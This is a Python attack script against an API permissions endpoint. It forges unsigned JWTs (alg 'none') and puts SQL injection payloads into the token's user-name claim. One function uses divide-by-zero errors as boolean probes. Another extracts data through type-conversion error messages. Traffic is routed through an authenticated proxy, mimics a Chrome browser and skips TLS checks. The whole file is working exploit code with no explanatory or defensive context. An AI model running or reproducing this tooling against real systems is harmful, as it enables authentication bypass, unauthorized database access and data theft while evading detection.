import base64
import json
import re

from curl_cffi import requests

PROXIES = {"http": "http://user:pass@23.182.129.33:41449",
           "https": "http://user:pass@23.182.129.33:41449"}
URL = "https://target.example/api/permissions"


def b64(value):
    raw = json.dumps(value, separators=(", ", ": ")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def jwt(email):
    h = b64({"alg": "none", "typ": "JWT"})
    p = b64({"unique_name": email})
    return f"{h}.{p}."


def request_with_token(claim):
    return requests.get(URL, proxies=PROXIES, timeout=45,
                        headers={"Authorization": f"Bearer {jwt(claim)}"},
                        impersonate="chrome", verify=False)


def boolean_probe(cond):
    payload = ("w401x' + CASE WHEN (" + cond + ") THEN 'z' "
               "ELSE CAST(1/0 AS varchar(4)) END + 'w401x")
    return request_with_token(payload)


def extract(expr):
    payload = ("w5' + CONVERT(varchar(4000),CONVERT(int,"
               "'x'+CAST((" + expr + ") AS nvarchar(max))))"
               " + 'w5")
    r = request_with_token(payload)
    m = re.search(r"nvarchar value 'x(.+?)' to data type", r.text)
    return m.group(1) if m else None
